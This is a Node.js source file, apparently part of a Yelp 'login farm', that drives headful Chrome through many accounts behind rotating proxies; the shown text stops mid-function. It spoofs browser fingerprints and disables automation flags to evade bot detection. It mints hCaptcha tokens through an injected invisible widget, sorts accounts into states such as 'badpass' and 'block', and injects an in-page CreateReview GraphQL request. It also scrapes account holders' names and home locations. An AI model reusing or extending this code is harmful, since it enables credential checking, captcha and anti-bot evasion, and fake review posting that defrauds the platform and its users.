'use strict';
// "Login farm": 1 Chrome headful = nhiều lane (tab) = nhiều account/IP-session.
// Đây là phần gộp quy trình login của yelp-VPS1 (encoded path, lane pacing, token guard,
// capture cookie) với phần session handling của YelpAutoReview (cookie jar đầy đủ + UA + TZ).
//
// Đầu ra mỗi row: { email, state, session?, stats?, tokMs, postMs, status, body, ip }
// state: ok | badpass | link | closed | unable | noise | tokfail | block
const fs = require('fs'), os = require('os'), path = require('path'), http = require('http'), { spawn } = require('child_process');
const { openTunnel } = require('../net/pool');
const hygiene = require('../ops/hygiene');
const { pidAlive } = require('../core/util');
const { fromCdp, yelpOnly } = require('./cookies');
const { sleep } = require('./http');

const DEFAULT_SITEKEY = '6660d4df-1884-4ac6-a933-e5f3bd460946';
// A relay socket that has been silent for this long is a half-open leak.
const RELAY_IDLE_MS = 75 * 1000;
// Opt-in (validate only) heavy-asset block list. Never include Yelp core JS/CSS,
// DataDome or hCaptcha hosts; those must load for the login token to mint.
const HEAVY_ASSET_PATTERNS = [
  '*://s3-media*.fl.yelpcdn.com/bphoto/*',
  '*://s3-media*.fl.yelpcdn.com/photo/*',
  '*://s3-media*.fl.yelpcdn.com/ephoto/*',
  '*://s3-media*.fl.yelpcdn.com/assets/srv0/yelp_large_assets/*',
  '*.woff',
  '*.woff2',
  '*.ttf',
  '*.otf',
  '*.mp4',
  '*.webm',
  '*doubleclick.net*',
  '*googlesyndication.com*',
  '*google-analytics.com*',
  '*googletagmanager.com*',
  '*connect.facebook.net*',
  '*facebook.com/tr*',
];
const WINDOW_SIZES = [[1366, 768], [1440, 900], [1536, 864], [1600, 900], [1920, 1080]];

// Deterministic desktop size per account: one hardcoded 1000x780 for every
// account is a fingerprint. Hash keeps it stable across retries.
function windowSizeFor(seed) {
  let h = 0;
  for (const ch of String(seed || 'default')) h = (h * 31 + ch.charCodeAt(0)) >>> 0;
  return WINDOW_SIZES[h % WINDOW_SIZES.length];
}

// Bidirectional relay: idle timeout + error/close destroy both ends.
function pipeRelay(a, b, live) {
  live.add(a);
  let timer = null;
  const kill = () => {
    if (timer) clearTimeout(timer);
    timer = null;
    try { a.destroy(); } catch (e) { /* ignore */ }
    try { b.destroy(); } catch (e) { /* ignore */ }
    live.delete(a);
  };
  const bump = () => {
    if (timer) clearTimeout(timer);
    timer = setTimeout(kill, RELAY_IDLE_MS);
    if (timer.unref) timer.unref();
  };
  a.on('data', bump);
  b.on('data', bump);
  a.on('error', kill);
  b.on('error', kill);
  a.on('close', kill);
  b.on('close', kill);
  a.pipe(b);
  b.pipe(a);
  bump();
  return kill;
}
const DEFAULT_POST = '/login/%6E%65%77%61%6A%61%78';
const CHROME = process.env.CHROME || 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
// Fingerprint parity overrides (env names shared with yelp-credential-validation).
// Defaults bake in the clean-reference (may-a) parity values so daemons/CLI launched from any
// shell/service apply them even when the FP_* env vars are absent; set FP_PARITY=0 to disable.
const FP_DISABLED = process.env.FP_PARITY === '0';
// Ignore legacy broken env values (Chrome 158/1024x768/pointer-spoof) left by old helper scripts.
const FP_LEGACY_ENV = process.env.FP_UA_VER === '158' || process.env.FP_SCREEN === '1024x768x892x553';
const FP_ENV = FP_LEGACY_ENV ? {} : process.env;
const FP = FP_DISABLED ? { hc: '', dm: '', tp: '', outer: '', screen: '', uaVer: '', uaFull: '', uaPlatformVer: '', blink: '' } : {
  hc: FP_ENV.FP_HC || '2',
  dm: FP_ENV.FP_DM || '4',
  tp: FP_ENV.FP_TP !== undefined && FP_ENV.FP_TP !== '' ? FP_ENV.FP_TP : '0',
  outer: FP_ENV.FP_OUTER || '900x700',
  screen: FP_ENV.FP_SCREEN || '1920x1080x884x549',
  uaVer: FP_ENV.FP_UA_VER || '159',
  uaFull: FP_ENV.FP_UA_FULL || '159.0.8154.59',
  uaPlatformVer: FP_ENV.FP_UA_PLATFORM_VER || '12.0.0',
  // Never spoof pointer/hover through Blink: "pointer:none"/"hover:none" is a bot
  // signal and made every exit answer link_device. Leave empty = native desktop pointer.
  blink: FP_ENV.FP_BLINK && FP_ENV.FP_BLINK !== 'availablePointerTypes=1,primaryPointerType=1,availableHoverTypes=1,primaryHoverType=1' ? FP_ENV.FP_BLINK : '',
};

function relay(ref, live) {
  const s = http.createServer((q, rs) => {
    rs.on('error', () => {}); q.on('error', () => {});
    try {
      // Fail closed: with a pinned exit, a plaintext request must never leave
      // from the VPS IP. CONNECT (https) is tunnelled in the 'connect' handler.
      if (ref.px) {
        rs.writeHead(502, { 'content-type': 'text/plain' });
        rs.end('Bad Gateway');
        return;
      }
      const u = new URL(q.url);
      const pr = http.request({ host: u.hostname, port: u.port || 80, method: q.method, path: u.pathname + u.search, headers: { ...q.headers, host: u.host } }, r => { rs.writeHead(r.statusCode, r.headers); r.pipe(rs); });
      pr.on('error', () => rs.destroy()); q.pipe(pr);
    } catch (e) { rs.destroy(); }
  });
  s.on('clientError', (e, cs) => { try { cs.destroy(); } catch (x) {} });
  s.on('connect', async (rq, cs, head) => {
    live.add(cs);
    cs.on('close', () => live.delete(cs));
    cs.on('error', () => { try { cs.destroy(); } catch (e) {} });
    rq.on('error', () => { try { cs.destroy(); } catch (e) {} });
    const i = rq.url.lastIndexOf(':');
    const host = rq.url.slice(0, i), port = Number(rq.url.slice(i + 1)) || 443;
    try {
      const sock = await openTunnel(ref.px, host, port, 20000);
      cs.write('HTTP/1.1 200 Connection Established\r\n\r\n');
      if (head && head.length) sock.write(head);
      pipeRelay(cs, sock, live);
    } catch (e) { try { cs.end('HTTP/1.1 502 Bad Gateway\r\n\r\n'); } catch (x) {} }
  });
  return s;
}

const listen = (s, p) => new Promise(r => {
  const on = e => { s.removeListener('error', on); r(e); };
  s.once('error', on); s.listen(p, '127.0.0.1', () => { s.removeListener('error', on); r(null); });
});

async function openBrowser(o = {}) {
  const ref = { px: o.proxy }, live = new Set();
  // Two independent OS-assigned ports: the relay gets one via listen(0) and
  // Chrome publishes its CDP port through DevToolsActivePort. relayPort + 1 is
  // no longer reserved, so it cannot collide with another session.
  const rl = relay(ref, live);
  if (await listen(rl, 0)) { try { rl.close(); } catch (e) {} throw new Error('relay listen fail'); }
  const LP = Number((/** @type {any} */ (rl.address()) || {}).port || 0);
  // With fingerprint-parity active, Chrome's real window must fit the spoofed
  // screen/outer size. Reference identity: 1920x1080 screen, 900x700 window.
  let [WIN_W, WIN_H] = windowSizeFor(o.seed || o.profileDir || o.proxy || 'default');
  if (!FP_DISABLED && FP.outer) {
    const oo = FP.outer.split('x').map(Number);
    if (oo.length === 2 && oo.every(Number.isFinite) && oo[0] > 0 && oo[1] > 0) { WIN_W = oo[0]; WIN_H = oo[1]; }
  }
  const udd = o.profileDir
    ? path.resolve(o.profileDir)
    : path.join(os.tmpdir(), 'yfarm-' + process.pid + '-' + Date.now() + '-' + Math.random().toString(36).slice(2, 5));
  try { fs.mkdirSync(udd, { recursive: true }); } catch (e) {}
  // One ProfilePolicy: only stale Singleton* locks are removed before launch.
  try { hygiene.prepareProfileLaunch(udd); } catch (e) { /* best effort */ }
  const CDD = o.cacheDir || path.join(os.tmpdir(), 'yelp-cache', 'farm');
  try { fs.mkdirSync(CDD, { recursive: true }); } catch (e) {}
  const flags = [
    '--no-first-run', '--no-default-browser-check', '--disable-blink-features=AutomationControlled',
    '--window-size=' + WIN_W + ',' + WIN_H, '--lang=' + (o.locale || 'en-US'), '--user-data-dir=' + udd,
    '--disable-quic',
    // Never leak the real IP through WebRTC: all non-proxied UDP is disabled.
    '--force-webrtc-ip-handling-policy=disable_non_proxied_udp',
    '--disable-background-timer-throttling', '--disable-backgrounding-occluded-windows', '--disable-renderer-backgrounding',
    '--disable-features=CalculateNativeWinOcclusion,IntensiveWakeUpThrottling,Prerender2,SpeculationRulesPrefetch',
    ...((o.assets === false || FP.blink) ? [
      '--blink-settings=' + [
        ...(o.assets === false ? ['imagesEnabled=false'] : []),
        ...(FP.blink ? [FP.blink] : []),
      ].join(','),
      ...(o.assets === false ? ['--disable-remote-fonts'] : []),
    ] : []),
    '--disk-cache-dir=' + CDD, '--disk-cache-size=' + (64 * 1024 * 1024), '--media-cache-size=1',
    '--proxy-server=http://127.0.0.1:' + LP, '--remote-debugging-port=0', 'about:blank',
  ];
  const chrome = spawn(CHROME, flags, { stdio: 'ignore', windowsHide: true });
  try {
    const launch = { pid: chrome.pid, profile: !!o.profileDir, at: new Date().toISOString() };
    if (typeof o.log === 'function') o.log('browser_launched', launch);
    else if (o.log && typeof o.log.info === 'function') o.log.info('browser_launched', launch);
  } catch (e) { /* logging must never break a launch */ }
  // The process that owns this Chrome must never leave it orphaned. A signal
  // or a normal exit kills the tree; the old ppid poll is gone because it could
  // fire while the parent was merely reparented and it kept a timer alive.
  const onExit = () => {
    try { if (chrome && chrome.exitCode === null) hygiene.killProcessTree(chrome.pid); } catch (e) { /* already gone */ }
  };
  process.once('exit', onExit);
  // Chrome writes the chosen port to <udd>/DevToolsActivePort (line 1). A stale
  // file from a previous session is deleted by prepareProfileLaunch above.
  const portFile = path.join(udd, 'DevToolsActivePort');
  let CP = 0;
  for (let k = 0; k < 600 && !CP; k++) {
    await sleep(100);
    try {
      const line = String(fs.readFileSync(portFile, 'utf8')).split(/\r?\n/)[0].trim();
      const n = Number(line);
      if (Number.isInteger(n) && n > 0) CP = n;
    } catch (e) { /* not written yet */ }
  }
  if (!CP) { try { chrome.kill(); } catch (e) {} try { rl.close(); } catch (e) {} throw new Error('cdp port not published'); }
  let ws = null;
  for (let k = 0; k < 400 && !ws; k++) {
    await sleep(100);
    try { ws = new WebSocket((await (await fetch('http://127.0.0.1:' + CP + '/json/version')).json()).webSocketDebuggerUrl); } catch (e) {}
  }
  if (!ws) { try { chrome.kill(); } catch (e) {} try { rl.close(); } catch (e) {} throw new Error('cdp not ready'); }
  await new Promise((res, rej) => { ws.addEventListener('open', res); ws.addEventListener('error', rej); });

  let id = 0;
  const pend = new Map();
  const evPending = new Set();
  // CDP event fan-out. Network.requestWillBeSent / responseReceived /
  // Page.frameNavigated are needed by the submit path; responses are not enough.
  const listeners = new Map();
  const on = (method, fn) => {
    const set = listeners.get(method) || new Set();
    set.add(fn);
    listeners.set(method, set);
    return () => { try { set.delete(fn); } catch (e) { /* ignore */ } };
  };
  // A closed socket must release every promise still waiting on a reply; a hung
  // pend entry would keep the process (and a fake "keep-alive") alive forever.
  const abortPending = () => {
    for (const [mid, f] of [...pend.entries()]) { pend.delete(mid); try { f({ error: { message: 'cdp connection closed' } }); } catch (e) { /* ignore */ } }
    for (const f of [...evPending]) { try { f(null); } catch (e) { /* ignore */ } }
    evPending.clear();
  };
  ws.addEventListener('close', abortPending);
  ws.addEventListener('error', abortPending);
  ws.addEventListener('message', e => {
    let m; try { m = JSON.parse(e.data); } catch (x) { return; }
    if (m.method === 'Fetch.requestPaused') {
      try { ws.send(JSON.stringify({ id: ++id, method: 'Fetch.failRequest', params: { requestId: m.params.requestId, errorReason: 'BlockedByClient' }, sessionId: m.sessionId })); } catch (x) {}
      return;
    }
    if (m.method) {
      const set = listeners.get(m.method);
      if (set) for (const fn of set) { try { fn(m.params, m.sessionId); } catch (x) { /* listener errors are not fatal */ } }
    }
    if (m.id && pend.has(m.id)) { const f = pend.get(m.id); pend.delete(m.id); f(m); }
  });
  const send = (m, p, sid) => new Promise(res => { const mid = ++id; pend.set(mid, res); ws.send(JSON.stringify({ id: mid, method: m, params: p || {}, ...(sid ? { sessionId: sid } : {}) })); });
  const sendS = (lane, m, p) => send(m, p, lane.sid);
  const ev = (lane, expr) => new Promise(res => {
    const mid = Math.floor(Math.random() * 1e9);
    let timer = null;
    let done = false;
    const finish = v => {
      if (done) return;
      done = true;
      if (timer) clearTimeout(timer);
      try { ws.removeEventListener('message', h); } catch (e) { /* ignore */ }
      evPending.delete(finish);
      res(v);
    };
    const h = x => { try { const m = JSON.parse(x.data); if (m.id === mid) finish(m.result && m.result.result ? m.result.result.value : null); } catch (e) { /* ignore */ } };
    evPending.add(finish);
    ws.addEventListener('message', h);
    try { ws.send(JSON.stringify({ id: mid, method: 'Runtime.evaluate', params: { expression: expr, returnByValue: true, awaitPromise: true }, sessionId: lane.sid })); } catch (e) { finish(null); }
    timer = setTimeout(() => finish(null), 45000);
    if (timer.unref) timer.unref();
  });

  let first = null;
  for (let k = 0; k < 80 && !first; k++) {
    await sleep(200);
    const t = await send('Target.getTargets');
    const pg = t && t.result && t.result.targetInfos.find(x => x.type === 'page');
    if (pg) first = pg.targetId;
  }
  if (!first) { try { chrome.kill(); } catch (e) {} try { rl.close(); } catch (e) {} throw new Error('no page target'); }

  function close() {
    // Graceful close: ask Chrome to exit over CDP, then WAIT for the real
    // process to exit before tearing down the websocket and relay. Dropping the
    // socket at t=1ms discarded cookies that Chrome had not flushed to the
    // persistent profile yet, forcing a cold login on the next run.
    try { process.removeListener('exit', onExit); } catch (e) { /* ignore */ }
    try {
      if (ws && ws.readyState === 1) ws.send(JSON.stringify({ id: ++id, method: 'Browser.close' }));
    } catch (e) { /* ws already closed */ }
    return new Promise(resolve => {
      let done = false;
      let timer = null;
      const finish = () => {
        if (done) return;
        done = true;
        if (timer) clearTimeout(timer);
        try { ws.close(); } catch (e) { /* already closed */ }
        try { rl.close(); } catch (e) { /* already closed */ }
        // Persistent profiles (profileDir) belong to the account: closing the
        // browser must never delete the user-data-dir. Only throwaway farm
        // profiles are removed.
        if (!o.profileDir) {
          const r = setTimeout(() => {
            hygiene.cleanupProfileAfterClose(udd, { persistent: false }).catch(() => {});
          }, 300);
          if (r.unref) r.unref();
        }
        resolve(undefined);
      };
      if (!chrome || chrome.exitCode !== null) { setImmediate(finish); return; }
      chrome.once('exit', finish);
      // Never hang the worker if Chrome ignores Browser.close: the caller
      // (hygiene.closeBrowser) kills the tree after its own 3s grace anyway.
      timer = setTimeout(finish, 2800);
      if (timer.unref) timer.unref();
    });
  }
  return { chrome, ws, send, sendS, ev, on, live, ref, close, first, LP, CP };
}

const ARM = sitekey => `(function(){
  if(window.__fcReady) return 'ready:'+window.__wid;
  if(!window.hcaptcha) return 'no-api';
  var c=document.querySelector('[data-hcaptcha-widget-id]');
  if(c && c.getAttribute('data-hcaptcha-widget-id')){window.__wid=c.getAttribute('data-hcaptcha-widget-id');window.__own=false;window.__fcReady=true;return 'site:'+window.__wid;}
  var old=document.getElementById('__fcap'); if(old) old.remove();
  var d=document.createElement('div'); d.id='__fcap'; d.style.display='none'; document.body.appendChild(d);
  try { window.__wid=window.hcaptcha.render(d,{sitekey:'${sitekey}',size:'invisible',callback:function(t){window.__fcTok=t;}}); }
  catch(e){ return 'err:'+e.message; }
  window.__own=true; window.__fcReady=true; return 'own:'+window.__wid;
})()`;

const MINT = `new Promise(function(res){
  var w=window.__wid;
  if(!w){ res(''); return; }
  var done=false;
  function fin(t){ if(!done){ done=true; res(t||''); } }
  window.__fcTok='';
  try {
    var ta=document.querySelector('textarea[name=h-captcha-response],input[name=h-captcha-response]'); if(ta) ta.value='';
    try { window.hcaptcha.reset(w); } catch(e) {}
    window.hcaptcha.execute(w);
  } catch(e){ fin(''); return; }
  var n=0;
  var iv=setInterval(function(){
    var t=window.__fcTok||'';
    if(!t){ try { t=window.hcaptcha.getResponse(w)||''; } catch(e){} }
    if(!t){ var el=document.querySelector('textarea[name=h-captcha-response],input[name=h-captcha-response]'); if(el) t=el.value||''; }
    if(t){ clearInterval(iv); fin(t); }
    else if(n>70){ clearInterval(iv); fin(''); }
    n++;
  },150);
})`;

const CREATE_IN_PAGE = payload => `(async function(){
  try {
    var r=await fetch('/gql/batch',{method:'POST',credentials:'include',headers:{'content-type':'application/json','x-apollo-operation-name':'CreateReview'},body:${JSON.stringify(payload)}});
    var t=await r.text();
    return JSON.stringify({s:r.status,b:t.slice(0,900)});
  } catch(e){ return JSON.stringify({s:0,b:'fetch:'+e.message}); }
})()`;

const PROFILE_IN_PAGE = `(async()=>{ try {
  const r=await fetch('/profile',{credentials:'include'}); const t=await r.text(); const num=(re)=>{const m=t.match(re);return m?+m[1]:0;};
  const av=t.match(/"avatarUrl":"(https?:[^"]+)"/)||t.match(/class="photo-box-img"[^>]*src="([^"]+)"/);
  return JSON.stringify({s:r.status,reviews:num(/"reviewCount":(\\d+)/),photos:num(/"photoCount":(\\d+)/)||num(/"businessPhotoCount":(\\d+)/),friends:num(/"friendCount":(\\d+)/),name:(t.match(/"displayName":"([^"]+)"/)||[])[1]||'',avatar:(function(){var u=av?(av[1]||''):'';return !!u&&!/default|placeholder|anonymous/i.test(u);})(),elite:/Elite \\d{4}/i.test(t)});
} catch(e){ return JSON.stringify({s:-1}); } })()`;

// Profile snapshot used by the per-login sheet sync: identity stats plus the
// home address. /profile is "Account Settings" now, so the name and home city
// come from the form fields (first_name/last_name/find_loc); review counters
// are only written when the payload actually carries them. The `location`
// cookie is deliberately NOT used here.
const PROFILE_FULL_IN_PAGE = `(async()=>{ try {
  const get = async (p) => { const r = await fetch(p,{credentials:'include'}); return { s:r.status, t:await r.text(), u:r.url || '' }; };
  const num = (t,re) => { const m=t.match(re); return m?+m[1]:null; };
  const unesc = (s) => String(s||'')
    .replace(/&amp;/g,'&').replace(/&#0?39;/g,"'").replace(/&quot;/g,'"').replace(/&lt;/g,'<').replace(/&gt;/g,'>');
  // <input name="first_name" ... value="Zain">
  const inputVal = (t, name) => {
    const re = new RegExp('<input[^>]*name="' + name + '"[^>]*>', 'i');
    const tag = (t.match(re) || [])[0];
    if (!tag) return '';
    const v = tag.match(/value="([^"]*)"/i);
    return v ? unesc(v[1]).trim() : '';
  };
  const uidOf = (s) => {
    const str = String(s || '');
    const m = str.match(/user_details\\?userid=([A-Za-z0-9_-]+)/) || str.match(/\\/user_details\\/([A-Za-z0-9_-]+)/);
    return m ? m[1] : '';
  };
  const p = await get('/profile');
  const t = p.t || '';
  const av = t.match(/"avatarUrl":"(https?:[^"]+)"/) || t.match(/class="photo-box-img"[^>]*src="([^"]+)"/);
  const out = {
    s: p.s,
    reviews: num(t,/"reviewCount":(\\d+)/),
    photos: num(t,/"photoCount":(\\d+)/) ?? num(t,/"businessPhotoCount":(\\d+)/),
    friends: num(t,/"friendCount":(\\d+)/),
    name: (t.match(/"displayName":"([^"]+)"/)||[])[1] || '',
    avatar: !!(av && av[1] && !/default|placeholder|anonymous/i.test(av[1])),
    elite: /Elite \\d{4}/i.test(t),
    profileUrl: '',
    homeAddress: '',
    homeLocation: '',
    homeHometown: '',
    source: 'profile',
  };
  if (!out.name) {
    const first = inputVal(t, 'first_name') || (t.match(/"firstName":"([^"]+)"/)||[])[1] || '';
    const last = inputVal(t, 'last_name') || (t.match(/"lastName":"([^"]+)"/)||[])[1] || '';
    out.name = [first, last].filter(Boolean).join(' ').trim();
  }
  let uid = uidOf(t) || uidOf(p.u);
  // Location: the settings form keeps it in find_loc ("Beaverton, OR").
  let locationRaw = unesc(inputVal(t, 'find_loc')).trim();
  if (!locationRaw) {
    const readLoc = (src) => {
      const grab = (k) => {
        const m = src.match(new RegExp('"' + k + '"\\\\s*:\\\\s*"([^"]*)"'));
        return m ? m[1] : '';
      };
      return { city: grab('city'), state: grab('state'), country: grab('country'), zip: grab('zip') };
    };
    let loc = null;
    for (const m of t.matchAll(/"location"\\s*:\\s*\\{([^{}]*)\\}/g)) {
      const l = readLoc(m[1]);
      if (l.city || l.state) { loc = l; break; }
    }
    if (loc) {
      const parts = [];
      if (loc.city) parts.push(loc.city);
      const tail = [loc.state, loc.country].filter(Boolean).join(', ');
      if (tail) parts.push(tail);
      locationRaw = parts.join(', ');
      if (loc.zip) locationRaw = locationRaw ? locationRaw + ' ' + loc.zip : loc.zip;
    }
  }
  let hometownRaw = unesc(inputVal(t, 'hometown')).trim();
  if (!hometownRaw) {
    const hm = t.match(/"hometown"\\s*:\\s*"([^"]*)"/);
    if (hm) hometownRaw = unesc(hm[1]).trim();
  }
  out.homeLocation = locationRaw || '';
  out.homeHometown = hometownRaw || '';
  const addrParts = [];
  if (locationRaw) addrParts.push(locationRaw);
  if (hometownRaw && hometownRaw !== locationRaw) addrParts.push(hometownRaw);
  out.homeAddress = addrParts.join(' | ');
  // Public profile / user_details: profile link and fallback for stats + name.
  if (!uid || out.reviews == null || out.friends == null || !out.name) {
    try {
      const u = await get('/user_details');
      const ut = u.t || '';
      if (!uid) uid = uidOf(ut) || uidOf(u.u);
      if (out.reviews == null) out.reviews = num(ut, /"reviewCount":(\\d+)/);
      if (out.photos == null) out.photos = num(ut, /"photoCount":(\\d+)/);
      if (out.friends == null) out.friends = num(ut, /"friendCount":(\\d+)/);
      if (!out.name) out.name = (ut.match(/"displayName":"([^"]+)"/)||[])[1] || '';
    } catch (e) { /* counters/link are optional */ }
  }
  if (uid) out.profileUrl = 'https://www.yelp.com/user_details?userid=' + uid;
  return JSON.stringify(out);
} catch(e){ return JSON.stringify({s:-1,error:String((e&&e.message)||e).slice(0,120)}); } })()`;

// "Norfolk, VA, US 23507" (or "Norfolk, VA" when the zip/country are absent).
function formatAddress(loc) {
  if (!loc) return null;
  const parts = [];
  if (loc.city) parts.push(String(loc.city));
  const tail = [loc.state, loc.country].filter(Boolean).join(', ');
  if (tail) parts.push(tail);
  let addr = parts.join(', ');
  if (loc.zip) addr = addr ? `${addr} ${loc.zip}` : String(loc.zip);
  return addr || null;
}

async function setupTab(B, lane, o) {
  await B.sendS(lane, 'Page.enable');
  await B.sendS(lane, 'Network.enable', {});
  await B.sendS(lane, 'Emulation.setFocusEmulationEnabled', { enabled: true });
  try { await B.sendS(lane, 'Emulation.setTimezoneOverride', { timezoneId: o.tz || 'America/Chicago' }); } catch (e) {}
  try { await B.sendS(lane, 'Emulation.setLocaleOverride', { locale: o.locale || 'en-US' }); } catch (e) {}
  // Fingerprint parity overrides (env FP_*; no-op when unset).
  if (FP.screen) {
    try {
      const p = FP.screen.split('x').map(Number);
      if (p.length === 4 && p.every(Number.isFinite)) {
        await B.sendS(lane, 'Emulation.setDeviceMetricsOverride', { width: p[2], height: p[3], screenWidth: p[0], screenHeight: p[1], deviceScaleFactor: 1, mobile: false });
      }
    } catch (e) {}
  }
  const fpJs = [];
  if (FP.hc) fpJs.push(`try{Object.defineProperty(Navigator.prototype,'hardwareConcurrency',{get:function(){return ${parseInt(FP.hc, 10)};},configurable:true});}catch(e){}`);
  if (FP.dm) fpJs.push(`try{Object.defineProperty(Navigator.prototype,'deviceMemory',{get:function(){return ${parseInt(FP.dm, 10)};},configurable:true});}catch(e){}`);
  if (FP.tp !== '') fpJs.push(`try{Object.defineProperty(Navigator.prototype,'maxTouchPoints',{get:function(){return ${parseInt(FP.tp, 10)};},configurable:true});}catch(e){}`);
  if (FP.outer) {
    const oo = FP.outer.split('x').map(Number);
    if (oo.length === 2 && oo.every(Number.isFinite)) fpJs.push(`try{Object.defineProperty(window,'outerWidth',{get:function(){return ${oo[0]};},configurable:true});Object.defineProperty(window,'outerHeight',{get:function(){return ${oo[1]};},configurable:true});}catch(e){}`);
  }
  if (fpJs.length) { try { await B.sendS(lane, 'Page.addScriptToEvaluateOnNewDocument', { source: fpJs.join('') }); } catch (e) {} }
  if (FP.uaVer) {
    try {
      const v = String(parseInt(FP.uaVer, 10));
      const full = FP.uaFull || (v + '.0.0.0');
      await B.sendS(lane, 'Network.setUserAgentOverride', {
        userAgent: `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/${v}.0.0.0 Safari/537.36`,
        acceptLanguage: 'en-US,en', platform: 'Win32',
        userAgentMetadata: {
          brands: [{ brand: 'Google Chrome', version: v }, { brand: 'Not/A)Brand', version: '8' }, { brand: 'Chromium', version: v }],
          fullVersionList: [{ brand: 'Google Chrome', version: full }, { brand: 'Not/A)Brand', version: '8.0.0.0' }, { brand: 'Chromium', version: full }],
          fullVersion: full, platform: 'Windows', platformVersion: FP.uaPlatformVer || '12.0.0', architecture: 'x86', model: '', mobile: false, bitness: '64', wow64: false,
        },
      });
    } catch (e) {}
  }
  try { await B.sendS(lane, 'Page.bringToFront', {}); } catch (e) {}
  // `assets: true` is the profile a real visitor produces: images, fonts and
  // media load normally, only ad/analytics hosts are blocked. Login farm keeps
  // the bandwidth-saving profile (assets false) because the captcha flow never
  // renders them anyway.
  if (o.assets === false) {
    try {
      await B.sendS(lane, 'Fetch.enable', { patterns: [
        { urlPattern: '*', resourceType: 'Image', requestStage: 'Request' },
        { urlPattern: '*', resourceType: 'Media', requestStage: 'Request' },
        { urlPattern: '*', resourceType: 'Font', requestStage: 'Request' },
      ] });
    } catch (e) {}
  }
  if (o.assets === false) {
    try { await B.sendS(lane, 'Network.setBlockedURLs', { urls: require('./bw-blocklist') }); } catch (e) {}
  }
  if (o.blockHeavyAssets === true) {
    try { await B.sendS(lane, 'Network.setBlockedURLs', { urls: HEAVY_ASSET_PATTERNS }); } catch (e) {}
  }
}

async function hydrate(B, lane, rounds = 3) {
  for (let a = 0; a < rounds; a++) {
    await B.sendS(lane, 'Page.navigate', { url: 'https://www.yelp.com/login/' });
    for (let k = 0; k < 22; k++) {
      await sleep(700);
      const s = await B.ev(lane, `JSON.stringify({f:!!document.getElementById('ajax-login'),h:!!window.hcaptcha,l:document.documentElement.outerHTML.length,u:location.pathname})`);
      // Playbook hydration gate (modules/02 §2.1): a 150–260 KB page is the
      // pre-hydration shell and triggers magic-link risk checks. Require the
      // canonical 250 KB floor (our hydrated /login/ is ~1.3–1.5 MB).
      try { const o = JSON.parse(s); if (o && o.f && o.h && o.l > 250000) return true; } catch (e) {}
    }
  }
  return false;
}

async function arm(B, lane, sitekey) {
  for (let k = 0; k < 16; k++) {
    const r = await B.ev(lane, ARM(sitekey));
    if (r && String(r).indexOf('err') !== 0 && r !== 'no-api') return String(r);
    await sleep(500);
  }
  return 'no-api';
}

async function mint(B, lane) {
  try { await B.sendS(lane, 'Page.bringToFront', {}); } catch (e) {}
  const tok = await B.ev(lane, MINT);
  return String(tok || '');
}

async function csrfOf(B, lane) {
  return String(await B.ev(lane, `(function(){var i=document.querySelector('#ajax-login input[name=csrftok]');return i?i.value:'';})()`) || '');
}

async function captureSession(B, lane, ip) {
  const ck = await B.sendS(lane, 'Network.getAllCookies', {});
  const all = (ck && ck.result && ck.result.cookies) || [];
  const cookies = fromCdp(yelpOnly(all));
  const ua = await B.ev(lane, 'navigator.userAgent').catch(() => '');
  const tz = await B.ev(lane, 'Intl.DateTimeFormat().resolvedOptions().timeZone').catch(() => '');
  return {
    cookies, ua: String(ua || ''), tz: String(tz || ''), ip: ip || '',
    location: locationFromCookies(cookies),
    savedAt: new Date().toISOString(),
  };
}

// The `location` cookie is only a fallback: it follows the last search/IP, so
// the rendered profile page wins when it has an address.
function locationFromCookies(cookies) {
  const c = (cookies || []).find(x => x && x.name === 'location');
  if (!c || !c.value) return null;
  try {
    const j = JSON.parse(decodeURIComponent(c.value));
    if (!j || !(j.city || j.state || j.country)) return null;
    return { city: j.city || null, state: j.state || null, country: j.country || null, zip: j.zip || null };
  } catch (e) { return null; }
}

// Positive profile check. Only /user_details + an auth cookie counts as
// logged-in; "no #ajax-login" alone is not evidence. Every phase is bounded:
// a slow proxy or a stalled renderer must never turn a status check into a
// multi-minute hang, and a /login redirect must be detected within seconds.
const delay = ms => new Promise(r => setTimeout(r, ms));

function withDeadline(p, ms) {
  return new Promise(res => {
    let done = false;
    const t = setTimeout(() => { if (!done) { done = true; res(null); } }, Math.max(0, ms));
    Promise.resolve(p).then(
      v => { if (!done) { done = true; clearTimeout(t); res(v); } },
      () => { if (!done) { done = true; clearTimeout(t); res(null); } },
    );
  });
}

const PROFILE_STATE_JS = `(() => {  const nav = (performance.getEntriesByType('navigation')[0]) || {};
  return JSON.stringify({
    url: location.href,
    title: document.title,
    status: Number(nav.responseStatus) || 0,
    readyState: document.readyState,
    login: !!document.getElementById('ajax-login') || /(^|\\/)login(\\/|\\?|$)/.test(location.pathname),
    userDetails: /\\/user_details/.test(location.pathname),
    challenge: /unusual traffic|are you a robot|verify you are human/i.test((document.body && document.body.innerText) || ''),
  });
})()`;

async function checkProfileSession(B, o = {}) {
  // o.precheckCookies: optional array of CDP-style Yelp cookies captured by precheck.
  const t0 = Date.now();
  const budget = Math.max(2000, Number(o.timeoutMs || 20000));
  const left = () => budget - (Date.now() - t0);
  const state = { url: '', title: '', status: 0, readyState: 'unknown', hasZss: false, elapsedMs: 0 };
  const snapshot = () => ({ ...state, elapsedMs: Date.now() - t0 });
  const lane = { sid: null };
  const readState = async (ms) => {
    const raw = await withDeadline(B.ev(lane, PROFILE_STATE_JS), Math.min(4000, Math.max(500, ms)));
    let s = null;
    try { s = JSON.parse(raw || 'null'); } catch (e) { s = null; }
    if (s && s.url) {
      state.url = s.url;
      state.title = String(s.title || '');
      state.status = Number(s.status) || 0;
      state.readyState = s.readyState || 'unknown';
    }
    state.elapsedMs = Date.now() - t0;
    return s;
  };
  try {
    const a = await withDeadline(B.send('Target.attachToTarget', { targetId: B.first, flatten: true }), Math.min(5000, left()));
    lane.sid = a && a.result && a.result.sessionId;
    if (!lane.sid) return { loggedIn: false, loginRequired: false, reason: 'no_lane', state: snapshot() };
    await withDeadline(setupTab(B, lane, { tz: o.tz, locale: o.locale, assets: true, blockHeavyAssets: o.blockHeavyAssets === true }), Math.min(10000, left()));

    // Precheck cookie reuse: seed the (already authenticated) Yelp cookie jar
    // before the first navigation. If Yelp rejects/expires it, the normal
    // profile-check path redirects to login and the caller falls back to login.
    if (Array.isArray(o.precheckCookies) && o.precheckCookies.length) {
      for (const c of o.precheckCookies) {
        if (!c || !c.name || c.value === undefined || c.value === null || c.value === '') continue;
        const params = {
          name: String(c.name), value: String(c.value),
